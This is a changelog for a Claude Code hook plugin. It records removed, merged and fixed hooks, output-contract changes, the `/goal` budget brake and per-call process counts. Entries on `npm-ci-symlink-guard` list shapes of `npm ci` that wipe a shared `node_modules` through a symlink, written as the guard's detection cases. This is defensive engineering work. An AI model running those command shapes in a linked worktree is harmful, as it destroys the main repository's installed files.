(count 132 to 129, 2026-12-07, lean cut round 3): removed `lifecycle/file-changed`, `teammate-idle/team-quality-gate` and `teammate-idle/team-synthesis-trigger`. Their only output was `additionalContext`, which `bin/output-guard.mjs` strips on FileChanged and drops on TeammateIdle, and they had no other effect. `lifecycle/cwd-changed` returns `watchPaths` only (its stack and skill hint was stripped the same way, and the `shell_cwd` it wrote had no reader since `git-validator` was deleted). `stop/session-summary` and `lifecycle/session-handoff-generator` read a tool counter that nothing writes, so the capture suggestion never fired and every handoff said `interrupted`; the suggestion, `tools_used` and that status branch are gone. `stop/task-completion-check` no longer reads the legacy todos file (no writer). `subagent-start/subagent-validator` drops the permission profile (stripped on SubagentStart) and the missing-skill stderr line. The SubagentStop dispatcher no longer calls `feedback-loop`, which hooks.json already runs. `pretool/skill/skill-tracker` keeps writing `skill-usage.log`: `.claude/scripts/skill-analyzer.sh` reads it. Follow-up, not changed here: Claude Code documents `additionalContext` for SubagentStart, and the output guard still strips it.

(count unchanged, 2026-12-07, lean cut second review round): `notify` and the SessionEnd dispatcher honor opt-outs saved under the former ids `notification/desktop`, `notification/sound` and `lifecycle/session-finalizer` (`lib/user-disabled.ts`, pinned by `__tests__/lib/merged-hook-opt-outs.test.ts`). Known window on the `ork-alpha` channel, which installs `main` with the committed `hooks/dist/`: from the merge of this cut until a release rebuilds dist, the config is ahead of the bundles. In that window (1) the old bundle ignores `--unrouted-only`, so every routed tool call runs the full dispatcher in both PreToolUse entries: guards run twice, observers record twice, the webhook forward fires twice, and the Context7 caps (10 a minute, 50 a session) are reached after half as many lookups; (2) `notification/notify` is not in the old bundle, so banners and bells are silent; (3) the old SessionEnd dispatcher lacks the finalizer and its separate entry is gone, so a clean exit leaves the sqlite session row `running`. The stable `ork` channel installs a release tag and is not affected.

(count unchanged, 2026-12-07, lean cut follow-ups from the first cull review): `lifecycle/pattern-sync-pull` no longer merges `~/.claude/global-patterns.json` into the project file (its only writer, `pattern-sync-push`, was removed) and keeps the distill step. `session-env-setup` seeded the tmp metrics file and no hook creates it now, so the dead paths that read it went too: `subagent-stop/subagent-quality-gate` lost `updateMetrics` (it returned early every time) and `lifecycle/session-cleanup` lost `archiveMetrics` and the `session-summary.jsonl` write (both gated on `getTotalTools() > 0`, always 0). The earlier changelog line that listed `session-env-setup` as "file written, no reader" is right about the reader side only: the file had readers, but nothing wrote it. Left for a later change, because removing them alters visible output: `stop/session-summary` (always exits at its under 20 tool calls gate) and `lifecycle/session-handoff-generator` (status is derived from a tool count that is always 0, so every handoff reads `interrupted`). Two shell tests whose hook folder is gone (`tests/unit/test-skill-hooks.sh`, `tests/unit/test-permission-posttool-hooks.sh`) were deleted. Comments fixed in `scripts/build-plugins.sh`, `scripts/unified-pretool-hooks.mjs`, `spec/cc-output-keys.spec.yml` and the telemetry-inspect skill example.

(count unchanged, 2026-12-07, lean cut group 4, tool-call matcher): the shipped PreToolUse has two entries. `pretool/tool-dispatcher` carries a matcher built by `unionMatcher` over the routed groups of `src/hooks/hooks.json` in `scripts/unified-pretool-hooks.mjs` (Bash, Write|Edit, Skill, the two MCP patterns, now written `mcp__context7__.*` and `mcp__memory__.*`, Agent, Read, AskUserQuestion, Workflow), so the guards start only for those tools. A second, matcher-less entry for the same handler with `--unrouted-only` keeps the `/goal` brake and the pre-tool webhook forward on every other tool and does nothing for routed ones. Cost: a routed tool call starts one more process (spawn ratchet and target raised from 2 to 3). Pinned by `__tests__/pretool-entry-matcher.test.ts`.

(count 136 to 134, registry 133 to 129, 2026-12-06, lean cut group 3, merges, behaviour unchanged): `notification/desktop` and `notification/sound` are one hook, `notification/notify`: both returned a top-level `terminalSequence` (OSC 777 banner, then BEL), Claude Code accepts one per hook, so the merged hook concatenates them in the old order and keeps each part's gate, legacy spawn path and failure isolation (`desktop.ts` and `sound.ts` stay as plain modules with their tests; `notify.test.ts` pins the combination). `permission-denied/denial-logger` and `denial-notification` are one module, `denial-recorder`: they shared `permission-denials.jsonl` (one wrote, one read the tail) and already ran back to back in `permission-denied/unified-dispatcher`; the recorder logs, then notifies, and returns the notifier's result, which the dispatcher ignored before too. `pretool/write-edit/unified-quality-dispatcher` is folded into `sync-write-edit-dispatcher`: after `architecture-change-detector` went it ran `security-pattern-validator` alone, so the validator is now a direct member (a deny stays a deny, the old deny test is ported to `sync-write-edit-dispatcher-validator-deny.test.ts`). `lifecycle/session-finalizer` runs inside `lifecycle/sync-session-end-dispatcher` (runOnFail, after the heartbeat finalizer) instead of as its own async SessionEnd entry: one node process fewer at SessionEnd, and the sqlite write is now synchronous inside the 30 s dispatcher budget. Async hook count 86 to 84.

(count 140 to 136, registry 139 to 133, 2026-12-06, lean cut group 2f, tool and prompt path): removed `posttool/chain-staleness-checker` (its only output was a `chain_stale` event appended to `~/.local/state/orchestkit/events.jsonl`, and `readEventsSince`, the one reader API of that log, has no caller outside tests; `lib/event-log` went with it), `posttool/expect/snapshot-recorder` (wrote `.claude/state/expect-snapshots/`, which nothing reads; the `--diff` flag of `/ork:expect` is a git diff scope), `pretool/Write/architecture-change-detector` and `pretool/bash/error-pattern-warner` (dispatcher members; the warner read `.claude/rules/error_rules.json`, whose only producer is `.claude/scripts/analyze_errors.py`, a repo-local script that is not in the shipped plugin and reads an `errors.jsonl` that no shipped hook writes), `prompt/worktree-advisory-consumer` and `lib/worktree-advisory` (the consumer read advisories that `writeWorktreeAdvisory` would write, and nothing calls it outside tests) and `skill/redact-secrets` (see below). `skill/redact-secrets` was one of two names in the un-disableable security set (`lib/security-hooks-registry.ts`, `SECURITY_HOOKS` in `bin/run-hook.mjs`). It only called `process.stderr.write` from an async PostToolUse hook and returned silent success, so it redacted and blocked nothing; `posttool/secret-handler` (AUDIT by default, REDACT on request) is the hook that can change output. The set is now `auto-approve-safe-bash` alone. Shipped PostToolUse handlers: Edit 13 to 11, Bash 8 to 6. Async hook count 90 to 86. `unified-advisory-dispatcher` keeps `sdlc-skill-nudge` and `affected-tests-finder`; `prompt/unified-dispatcher` keeps its delivery cap logic (`mustDeliverContext`, `fitContext`), now unused by any member (follow-up).

(count 144 to 140, registry 145 to 139, 2026-12-06, lean cut group 2e, session and event hooks): removed `lifecycle/analytics-consent-check` (a SessionStart notice that pointed at `/ork:feedback`, a skill that does not exist, and read a `consent-status.json` nothing writes), `lifecycle/prefill-guard` (scanned the plugin's own shipped skills for prefill words, a CI-time check run on user machines), `lifecycle/analytics-liveness-check` and `lifecycle/hook-token-check` (watchdogs whose only output was `process.stderr.write` from an async SessionStart hook; their return value is `outputSilentSuccess()`, so nothing reaches Claude, and Claude Code documents no channel for async stderr), `lifecycle/model-switch-telemetry` (appended `~/.claude/analytics/model-switch.jsonl`; `lifecycle/model-switch-consent` imports only the payload readers in `lib/session-staleness.ts` and never opens that file, and `ork:analytics` has no query for it) and `elicitation/elicitation-result-logger` (logged the result, nothing read the log). `sync-session-dispatcher` keeps `mcp-health-check`. The async doctor check for dead analytics writers is now a manual `stat` comparison in the doctor skill. Async hook count 93 to 90. `lifecycle/telemetry-dark-check` has the same async-stderr-only shape and was not on the approved list, so it stays.

(count unchanged at 144, registry 147 to 145, 2026-12-06, lean cut group 2d, task progress pair): removed `task-created/task-progress-initializer` and `task-completed/task-progress-tracker`. They only read each other: the initializer wrote `task-progress-state.json` from a `[1/N]` subject prefix and the tracker drew a `[######....] 3/7` bar on stderr, which a synchronous TaskCompleted hook with exit 0 never shows. Nothing else reads the file. `sync-task-created-dispatcher` now runs `creation-tracker` only and `sync-task-completed-dispatcher` runs `completion-tracker` and `task-commit-linker`. The regression test that reset the progress batch in `state-machine-subagent-retry-regressions.test.ts` went with the initializer.

(count unchanged at 144, registry 150 to 147, 2026-12-06, lean cut group 2c, write-only queues): removed `subagent-stop/auto-spawn-quality` and `subagent-stop/multi-claude-verifier` (each wrote a queue file, `.claude/context/spawn-queue.json` and `.claude/context/verification-queue/`, that nothing reads, and returned a `systemMessage` saying "queued" while nothing acted on it) and `subagent-start/issue-context-injector` (it returned the GitHub issue text as `systemMessage`, which `subagent-start/unified-dispatcher` forwarded as a user-visible banner, not as subagent context; only `additionalContext` reaches the subagent). `sync-subagent-stop-dispatcher` now runs `empty-result-detector`, `subagent-quality-gate` and `retry-handler`; `subagent-start/unified-dispatcher` runs attribution and `subagent-validator` only, so its 800 token budget loop is gone. Kept on purpose: `subagent-stop/feedback-loop` because it marks the agent's task completed or failed in the task registry that `pretool/task/task-existence-gate` and `posttool/task/agent-task-auto-register` read through `getTaskByAgent` (`lib/task-integration.ts:319` returns only pending or in_progress tasks), and `retry-handler` is the only other writer of a status.

(count unchanged at 144, registry unchanged at 150, 2026-12-06, lean cut group 2b, session rule reports): removed `instructions-loaded/priority-map` (a fixed "CLAUDE.md wins" paragraph built from file names), `instructions-loaded/drift-detection` (a rule hash cache that only it read), `instructions-loaded/rule-conflicts` (six keyword pairs, false-positive prone) and `instructions-loaded/smart-suggestions` (suggested rule files such as `docker-conventions.md` that ork never ships), plus the `classify-source` helper that served priority-map and the `DriftCache`, `ProjectSignal` and `LoadedInstructionsState` types. All four were dispatcher members with no entries row, so counts do not move. Kept: `session-rules-audit` (still runs `content-dedup` and `debt-surfacer`, whose ledger reaches the model as SessionStart context) and `instructions-loaded-dispatcher` (still runs `token-budget-tracker`, a once per session user warning).

(count 146 to 144, registry 158 to 150, 2026-12-06, lean cut group 2a, the Setup chain): removed `setup/sync-setup-dispatcher`, `setup/unified-dispatcher`, `setup/first-run-setup`, `setup/setup-check`, `setup/setup-maintenance`, `setup/setup-repair`, `setup/monorepo-detector` and `lifecycle/dependency-version-check`. The chain was legacy v4.25 scaffolding that fires only on `--init` and `--maintenance`: `first-run-setup`, `setup-check`, `setup-maintenance` and `setup-repair` guarded and trimmed a marker and default config that only setup read, `unified-dispatcher` discarded the result of `dependency-version-check` (a 16 entry 2020 to 2023 CVE list), and `monorepo-detector` printed generic `--add-dir` advice once. The `Setup` event left hooks.json with them (its second entry was only `webhook-forwarder`), so the `setup` bundle (`src/entries/setup.ts`, its esbuild entry, the `setup` prefix in `run-hook.mjs`) is deleted too and split bundles go from 10 to 9. `Setup` stays in the `HookEvent` union. Async hook count 94 to 93, event types 28 to 27.

(count unchanged at 146, registry 160 to 158, 2026-12-06, lean cut group 1): removed two dispatcher members that could not act. `subagent-start/context-gate`: SubagentStart cannot block and its payload carries no `tool_input`, and `subagent-start/unified-dispatcher` read only `.continue`, so its spawn-limit warnings were dropped; it also wrote `agent-state.json`, which nothing read. `subagent-stop/output-validator`: its one block condition (`outputDelivered && !output`) is never true, and a pass wrote a log file nobody read. `sync-subagent-stop-dispatcher` keeps its block short-circuit tests, now probed through a mocked `subagent-quality-gate`.

(count 162 to 146, registry 179 to 160, 2026-12-06, hook cull PR 1): removed 21 hooks that produce nothing anyone uses. Log line only, no reader: `posttool/tool-batch-observer`, `prompt/prompt-expansion-observer`, `notification/message-display-observer`, `prompt/frustration-detector`, `lifecycle/directory-added`, `posttool/config-change/security-auditor`. File written, no reader: `posttool/metrics-bridge`, `subagent-stop/skill-channel-tracker`, `skill/coverage-check`, `skill/evidence-collector`, `lifecycle/type-error-indexer`, `lifecycle/session-env-setup`, `stop/security-scan-aggregator`. Duplicates a Claude Code built-in (CC warns on oversized instruction files itself): `lifecycle/rules-size-check`. Served a mechanism that no longer exists: `lifecycle/nudge-outcome-resolver`, `lifecycle/pattern-sync-push`, `lifecycle/cleanup-envelope-corruption`, `lifecycle/sweep-stale-worktrees`, `pretool/input-mod/write-headers`. Delivered nothing: `lifecycle/pre-compact-saver` and `lifecycle/post-compact-recovery` (Claude Code docs: PostCompact hooks have no decision control, so the recovery text never reached the model). Each had its registration, entries map row, dispatcher row (frustration-detector, skill-channel-tracker, metrics-bridge, write-headers, pattern-sync-push, config-change/security-auditor), tests and fh-ready baseline row removed together. `lib/nudge-outcome-state` went with them (its last readers were the resolver and the recovery hook). Four events lost their only listener and left hooks.json: PostToolBatch, UserPromptExpansion, DirectoryAdded, MessageDisplay. Kept on purpose: the schema locks in `lib/telemetry-schemas.ts` for the files these hooks wrote (a follow-up can drop them), and `DirectoryAdded` in the `HookEvent` union. Async hook count 108 to 94, event types 32 to 28, Stop command hooks 12 to 9, PostToolUse Edit handlers 14 to 13.

(count unchanged, 2026-12-06, agent bundle removed): with `agent/security-command-audit` gone the `agent` bundle registered no hooks, so `src/entries/agent.ts`, its esbuild entry, the `agent` prefix in `run-hook.mjs` and the `agent` rule in `lib/input-validator.ts` are deleted. Split bundles go from 11 to 10. An `agent/...` hook name is now an unknown prefix and `run-hook.mjs` exits without loading a bundle, as it did for the empty registry. `tests/skills/structure/test-hook-reference-integrity.mjs` failed on the empty bundle; it is unchanged.

(count unchanged, 2026-12-05, hook output contract review R2): `posttool/tool-dispatcher`, the one PostToolUse entry the shipped hooks.json registers, recorded a rewake member's block only on `continue:false`, so `stale-import-detector`'s `decision: "block"` was dropped; it now takes both shapes, as `run-hook.mjs --rewake` does. The same `continue`-only check is fixed in `pretool/write-edit/unified-quality-dispatcher` (a validator deny now passes through) and in `pretool/tool-invocation-linter` (its reserved `block` severity returns a deny, not `continue:false`). `subagent-stop/sync-subagent-stop-dispatcher` keeps the other members' messages when it lets a `stop_hook_active` subagent stop. `outputConfigChangeBlock()` no longer adds `systemMessage`, which CC discards on ConfigChange. No hooks.json registration moved.

(count unchanged, 2026-12-05, hook output contract audit): four output-contract fixes, each measured on CC 2.1.337 with a headless `claude -p` probe or reproduced in code first. (1) `outputDeny()` drops `continue:false` and `stopReason`, so a PreToolUse deny keeps Claude's turn (the old shape ended it, stop_reason `tool_use`); `outputDenyAndStop()` keeps the halt for the `/goal` brake only, and `pretool/bash/sync-bash-dispatcher` now short-circuits on a `permissionDecision` deny. (2) `outputBlock()` is gone: Stop and SubagentStop use `outputStopBlock`, PostToolUse `outputPostToolBlock`, ConfigChange `outputConfigChangeBlock`, Elicitation `outputElicitationBlock`, all top-level `decision: "block"` plus `reason` (a SubagentStop `continue:false` did not keep the subagent working, `decision: "block"` did); `outputStopSession()` is the explicit halt. `subagent-stop/sync-subagent-stop-dispatcher` short-circuits on `decision: "block"` and does not repeat a block when `stop_hook_active` is set; `run-hook.mjs --rewake` maps `decision: "block"` to exit 2. (3) `outputAllowWithContext()` is gone: it set `permissionDecision: "allow"` on advisory text and skipped the permission prompt (a `touch` needing approval ran unprompted); PreToolUse advisors use `outputPreToolModelHint`, `posttool/ui-change-detector` uses a PostToolUse context. (4) Deleted `agent/security-command-audit` and `pretool/task/unified-agent-safety-dispatcher` (its only member): no hooks.json entry named the hook, and its one caller ran on PreToolUse `Agent` while it acted only on `Bash`, so it never wrote a line. The `agent` bundle stays as an empty registry; the security set is now `auto-approve-safe-bash` and `redact-secrets`. No hooks.json registration moved.

(count unchanged, 2026-12-04, #5497): `lineage-recorder` no longer drops an agent whose meta file has no `toolUseId`. `tool_use_id` on a `source: "lineage"` row is now optional: the row keeps `parent_agent_id` and `spawn_depth` and omits the key. A present but empty or non-string `toolUseId` still writes nothing. Which rows join: a `lineage` row joins the `start` row on `agent_id` always, and joins the PreToolUse (`pretool`) row on `tool_use_id` only when the key is present; rows without it cannot be joined to their PreToolUse intent.

(count 163 to 162, 2026-12-04, #4694): retired `lifecycle/pre-compact-task-done-prompt`. Since #4692 it printed nothing and never blocked, so it only wrote `pre-compact-decisions.jsonl` rows and the nudge-outcome marker. Removed with it: its registration, entries-map line, fh-ready baseline row, tests, `lib/breakpoint-keywords` (its only user) and the `ORK_NO_PRECOMPACT_PROMPT` switch. Kept on purpose: `lib/nudge-outcome-state`, `lifecycle/nudge-outcome-resolver` and the marker read in `post-compact-recovery`. They still compile and run, but nothing writes the marker now, so they are dead plumbing and a follow-up can remove them together with the `pre-compact-decisions.jsonl` schema and inventory row. No code outside the nudge reads `pre-compact-decisions.jsonl`.

(count unchanged, 2026-11-29, #5466, #5171): `subagent-stop/unified-dispatcher` gained `lineage-recorder`. At SubagentStop it reads CC's `subagents/agent-<agent_id>.meta.json`, beside the `agent_transcript_path` transcript, and appends one `source: "lineage"` row per agent to `.claude/logs/subagent-spawns.jsonl` (`agent_id`, `session_id`, `tool_use_id`, `parent_agent_id` when set, `spawn_depth`). The meta file is undocumented, so a missing file, bad JSON, a missing or wrongly typed field, depth 0 (in-process teammates) or a nested depth with no parent writes nothing. Meta files with no `toolUseId` therefore get no row (measured on CC 2.1.332: 37 of 768 depth-1 agents). The row carries the stop time, so every reader of that log that counts spawns now skips it (`lib/spawn-log.ts` `dropLineageLines`: `context-gate`, `watchdog`, `pre-compact-guard`, `pre-compact-task-done-prompt`; `ork-extras:audit-activation` filters it too). The per-agent claim moved to `lib/spawn-log.ts` and is shared with the start row. No registration moved: the dispatcher was already on SubagentStop.

(count unchanged, 2026-11-26, #4684): the `/goal` budget brake trips live and is keyed per run (`prompt_id`), not per session. A `/goal` continuation fires no UserPromptSubmit, and `stop/goal-tracker` closed the run at the first Stop, so turns 2 and later were never counted. Now `prompt/goal-tracker` only records and never blocks, `stop/goal-tracker` tallies every Stop and writes `.claude/state/goal-budget-tripped.<session_id>.json` once per run at `ORK_GOAL_MAX_TURNS` (30) or `ORK_GOAL_MAX_TOKENS` (250000), `pretool/tool-dispatcher` answers every tool call of that run with deny plus `continue: false`, and `lifecycle/goal-budget-guard` only closes the open run. A `<task-notification>` prompt carries a new `prompt_id`, so it moves the run and its brake instead of closing them. While the session's brake file exists every tool call of the session is denied, whatever its `prompt_id`, including a subagent's; a call with no `session_id` is denied while any brake exists. Only a user prompt that carries both ids, or deleting the file, releases it; bare `/goal` is a status query and releases nothing; SessionEnd keeps it. An unreadable goal history trips it at Stop. `stop/goal-tracker` is synchronous (async hook count 109 to 108) so the brake is on disk before the next tool call. It trips at Stop, so one long turn can pass the cap by that turn's tool calls. The old `_PER_SESSION` variable names still work. Measured on CC 2.1.332: a deny alone did not end a live `/goal` run; the stop from `continue: false` has not been measured live.

(count unchanged, 2026-11-26, #4684): `posttool/check-plugins-drift` nudges instead of blocking. On src/ build-input drift with no plugins/ rebuild it returned `continue:false`, and since CC honours `continueOnBlock` on prompt hooks only, that stopped the whole turn after an edit that had already landed. The same rebuild reminder ("Run: npm run build") now rides PostToolUse `additionalContext` with `continue:true`. Detection, the 1-hour snapshot window and the git-timeout rule are unchanged. Test: `__tests__/lifecycle/plugins-drift.test.ts` asserts `continue:true`, no `stopReason`, and the nudge text in `hookSpecificOutput.additionalContext`; it failed against the old source. No registration moved.

(count 183 to 182, 2026-11-24, auto mode walls): `pretool/bash/default-timeout-setter` deleted. It wrote `timeout: 120000` into every Bash call that had none, which is Claude Code's own default, so it changed no behaviour; it also rebuilt the input from `command` and `description` only, so a `run_in_background` call lost the flag. In auto mode the classifier reviews a call before PreToolUse hooks run, and any changed input voids that review: CC refuses the call ("a hook changed this call's input after auto mode reviewed it") and every sibling call in the same response. Measured on one machine, `~/.claude/permission-denials.jsonl` 18 to 24.11.2026: 1,454 "Classifier unavailable" rows against 16 real verdicts; diffing each walled call's `tool_use.input` against the input the hook produced, 425 differed only by the added timeout, about 190 by an `rtk` rewrite (a user-level hook, not ork) and 804 were sibling calls voided by one of those. `gh-label-enforcer`, the one Bash rewriter left, now advises instead of rewriting when `permission_mode` is `auto`, and still appends `--label` in every other mode. `unified-advisory-dispatcher` no longer emits `updatedInput` at all. Tests: `__tests__/pretool/sync-bash-dispatcher-input-chain.test.ts` drives the real `syncBashDispatcher` with no timeout in five permission modes, a `run_in_background` call, and `gh issue create` in and out of auto mode; run against the old source it fails 10 of 12. The empty-payload rule of `output-guard` stays pinned by `output-guard-cc-contract.test.ts`; the two runner-level tests that used the setter now use `gh-label-enforcer` and `error-pattern-warner`.

(count unchanged, async 110 to 109, 2026-11-17, hook text cuts 3 of 3): `lifecycle/cc-version-check` now reaches the person, not the model. Its could-not-resolve and above-matrix notices used `additionalContext` (SessionStart): 282 and about 390 bytes in the model's context on every session that hit them, the second worded as an instruction to the model. Both now use `systemMessage` through `outputWithNotification`, the channel the below-floor warning already used, and carry no `hookSpecificOutput`. The hook is also registered SYNC now (the `async` flag is dropped from both hooks.json copies, timeout 3 s kept): an async hook's `systemMessage` is delivered to the model on the next turn and is not shown to the person, so the channel change alone would have left the notice model-facing and invisible to the person. That also means the below-floor warning, which used the same channel under the same async flag, now reaches the person for the first time. The adoption notice reads as a pointer for the person ("Run /release-notes ...", "see ..."); its version, doctor-reference path and cc-adoption query are unchanged. Tests: those that asserted on `additionalContext` now assert on `systemMessage` and on the absence of `hookSpecificOutput` together; one before/after test pins both texts; a wiring test pins the hook sync in both hooks.json copies; the three pinned async counts go 110 to 109. The Lab page for this change shows all three cuts side by side. Not observed in a live session: the sync display of a SessionStart `systemMessage` rests on the CC hooks documentation.

(count unchanged, 2026-11-17, hook text cuts 2 of 3): `posttool/failure-handler` drops its generic tips table and keeps the structured-error path. The table held ten unanchored regexes ("File not found", "Resource is locked", ...) that fired on any failure whose text merely contained a common word: `lock` matches `blocked` and `clock`, so a refused terminal input was answered with "Resource is locked. Wait for the lock to be released or check for stale locks." in the model's context. RFC 9457 structured errors still inject their title, category and retry guidance; unstructured failures are silent. Failure counting and the debug-mode auto-enable after 3 failures are untouched, and are now pinned by a test (none existed). Tests: the old tip assertions become eleven injects-nothing cases that carry the old tip text beside them, the blocked-input regression with a positive control that the removed regex really matched, a structured error whose text also matched an old pattern, and the two counting cases.

(count unchanged, 2026-11-17, hook text cuts 1 of 3): `prompt/visual-style-nudge` is now opt-in and off by default. Its message carried one person's chat style (render budget, icon set, the glyph skill name) as plugin default text on every shaped prompt. `ORK_VISUAL_STYLE_NUDGE=1` turns it on; `ORK_VISUAL_STYLE_NUDGE_FILE` points at the user's own reminder text (first 1500 characters), and without it the reminder is one neutral line (189 characters, down from 867). Off means silent before the throttle counter is touched, so opting in mid-session still fires on the next qualifying prompt. The per-fire ordinal prefix stays, so dispatcher delta detection still cannot swallow re-anchors. Documented in the output-modes guide; the Triggering line of the visual-style rule now says opt-in. The file is read only when it is a regular file, and only its first bytes, so a directory, a FIFO or a huge file cannot block or slow a prompt; the cap counts characters, so a surrogate pair (most emoji) is never cut in half. Tests 17 to 25 (the sub-agent caveat test goes with the text it pinned): the old text is pinned as a constant next to the new default, off-by-default and exact-value-only enabling with a positive control, file text, missing, empty, non-file, oversized and multi-byte files.

(count unchanged, 2026-11-15, session stamp): `lifecycle/session-registrar` now stamps every session with the plugin version and the rule version it ran under. `ork_version` was NULL in 11534 of 11534 rows of the local `sessions.db` (2026-05-27 to 2026-11-15): `getOrkVersion()` read `package.json` three levels above the bundle, the installed plugin root has none there (only `hooks/package.json`, version 1.0.0, which is not the plugin version), and the error was swallowed into NULL. It now walks up from the bundle to `.claude-plugin/plugin.json`, then `plugin.json`. New migration `006-rules-hash.sql` adds `sessions.rules_hash`, a sha256 from the new `lib/rules-hash.ts` over the user-level `CLAUDE.md`, its `@` imports, `rules/**/*.md` and the active output style, in a fixed order. Both fail loud: an unresolved manifest or an empty rule set is stored as the token `ork_version_unresolved` / `rules_hash_empty` and logged as one line, never NULL, never the hash of nothing; NULL now means only a row written before 006. New read-only `bin/sessions-under.mjs <rules_hash | 8+ hex prefix | ork_version>` lists repo, branch, worktree, start and end per session, exits 1 with a stderr line on zero matches and 2 on a DB before 006. Tests: `__tests__/lifecycle/session-stamp.test.ts` (one case reads the real installed layout under `~/.claude/plugins/cache/orchestkit/ork`, skipped where none is installed) and `__tests__/bin/sessions-under.test.ts`; the resolver cases ran red against the old resolver before the fix, and every new case was shown red by reverting the fix it guards.

(count unchanged, 2026-11-10, #5166 review follow-up): `pretool/bash/npm-ci-symlink-guard` now resolves the shapes the first version let through: a value option before the subcommand (`npm --loglevel warn ci`, `npm -w api ci`), `-C` as the prefix, subshells (a `cd` inside one ends when it closes, so `(cd /other) && npm ci` is checked in the original directory, and the `)` of a `$(...)` command substitution does not count as a subshell end; both found by Vercel Security Review; the guard now also fails closed: it reads the command several ways, with substitutions blanked, as raw text and each substitution body alone, and if any reading finds a clean install it checks the cwd and every `cd`, prefix and target directory, denying when any has a linked `node_modules`), a `~` path, a quoted `cd` path with a space, wrappers (`env`, `time`, `command`, `exec`, `nohup`, `nice`) and a backgrounding `&`. `lib/fs-probe.ts` `isSymlinkPath` now fails closed: only ENOENT and ENOTDIR read as not-a-link; any other `lstat` error answers true. Tests committed red first.

(count unchanged, 2026-11-09, #5148 follow-up): new `pretool/bash/npm-ci-symlink-guard`, a member of `sync-bash-dispatcher` (Phase 1, after `network-egress-guard`) and of the pretool entries map; no hooks.json entry of its own, so `validate-counts.sh` is unchanged and the entries-map handler count moves 182 to 183. `npm ci` deletes `node_modules` by following a symlink, so in a worktree whose `node_modules` links to a shared tree (`bin/worktree-reclaim.sh`) it empties the main repository's tree while printing success. `dangerous-command-blocker` denied that until #3841 deleted it, and a `permissions.deny` rule cannot replace it (a rule sees only the command text, not the link). The guard resolves the target directory from `--prefix`, a preceding `cd`, the input cwd or the project dir, and denies only when that `node_modules` is a symlink, naming `npm install` as the safe command. The `lstat` probe is injected from the new `lib/fs-probe.ts` (FH-ready). Tests: `__tests__/pretool/bash/npm-ci-symlink-guard.test.ts`, committed red first.

(count 161 to 163, skill-scoped 10 to 12, no hook added, 2026-11-05, #5078): `bin/count-hooks.sh` now counts frontmatter handlers by `type`, as it counts `hooks.json`, not by the string `run-hook`. `freeze` and `careful` run their own script, so they were left out.

(count unchanged, 2026-10-31, yellow-refactor M1 phase 1): new `pretool/tool-dispatcher`, in the pretool entries map only, NOT in hooks.json (default off). It runs every ork PreToolUse handler for the tool in one process and forwards the event once (shipped hooks.json forwards it twice per Bash/Write/Edit/Read call). `scripts/unified-pretool-hooks.mjs --out <path>` writes the flag-on hooks.json variant; `validate-registry.mjs` counts the variant as a reachable, uncounted dispatch path. Correction, same day: a fresh `claude -p --debug-file` session showed CC launches an identical command once per event, so the forwarder never ran twice and phase 1 alone saves 1 process per call.

(count unchanged, 2026-10-31, yellow-refactor M1 phase 2): new `posttool/tool-dispatcher`, entries map only, NOT in hooks.json (default off). It runs every ork PostToolUse handler for the tool in one process; its route table mirrors the shipped PostToolUse groups exactly (asserted by test) and matches the way CC does. Context and messages from every handler are merged; only formerly-sync handlers may block or replace tool output; each handler is isolated. The flag variant (`scripts/unified-pretool-hooks.mjs --out <path>`) now also keeps every PostToolUse group matcher pointing at the one identical dispatcher command (CC dedupes it to one process) and drops PostToolBatch (`tool-batch-observer`, variant only). Live ork hook processes per call, fresh session on CC 2.1.316 (docs/hook-process-measurements/2026-10-31-*-live.json): Bash 10 to 2, Edit 16 to 2, Read 4 to 2, PostToolBatch 1 to 0 per batch.

(count unchanged, 2026-11-01, yellow-refactor M1): the flag variant's PostToolUse is now ONE entry for `posttool/tool-dispatcher` with the union of the shipped group matchers (`unionMatcher`), instead of the same command in every group. The earlier count of 2 per call held only because CC dedupes identical commands, which no test proved. `scripts/spawn-ratchet.mjs` (folded from 291741ac0) holds the shipped counts by baseline and checks its under-3 target against this variant: Bash, Edit, Write and Read each 2.

(count unchanged, 2026-11-01, #4962 HOLD 6556481069): `posttool/tool-dispatcher` now mirrors `asyncRewake` as a `rewake` role, so stale-import-detector's stop still blocks with its reason in flag-on mode; a sync or rewake handler missing from the build blocks (fail closed), a missing plain async one is skipped as `run-hook.mjs` does. Both dispatchers route through `lib/cc-matcher.ts`, exactly as CC reads the shipped matchers.

(count unchanged, 2026-11-01, #4962 HOLD 6556943971): both tool dispatchers run each handler within its hooks.json timeout (`lib/budget.ts`); PostToolUse guards (sync, rewake) run before observers; a handler over budget is abandoned with no verdict, as when CC killed it. Run budgets are 50 s under fixed 60 s variant entry timeouts, and `run-hook.mjs` exits once a dispatcher's output is flushed (`EXIT_AFTER_EMIT`), so abandoned work cannot hold the verdict.

(count unchanged, 2026-11-01, #4962 HOLD 6557208634): a timer cannot pre-empt synchronous work, so every execSync, execFileSync and spawnSync call reachable from either tool dispatcher carries a child-process timeout (a real kill; scan test `__tests__/lib/dispatcher-sync-bounds`), and a result that arrives after its budget is discarded. A guard verdict lost to its budget fails closed: PostToolUse blocks, PreToolUse denies, each naming the hook; an observer over budget stays silent.

(count unchanged, 2026-11-01, #4962, conductor263): a guard that THROWS fails closed the same way (PostToolUse blocks, PreToolUse denies, naming the hook). `run-hook.mjs` would not: its catch (`run-hook.mjs:965`) emits a silent continue (`:976`) for every hook outside `FAIL_CLOSED_WHEN_MISSING`. Observers that throw stay silent.

(registry count unchanged, shipped entries 104 -> 103, 2026-11-11, operator yes): the build ships `unifiedToolHooks(src/hooks/hooks.json)` (no `--shipped`), so the shipped file has no PostToolBatch. Its only listener, `posttool/tool-batch-observer`, wrote one log line per batch that nothing read. A successful Bash, Edit, Write or Read call now starts 2 hook processes instead of 3, and every path drops by one (`spawn-ratchet.mjs`, baseline lowered in the same PR). The registry keeps the observer; adding `--shipped` back is the rollback. The #5003 entry below describes the earlier `--shipped` default.

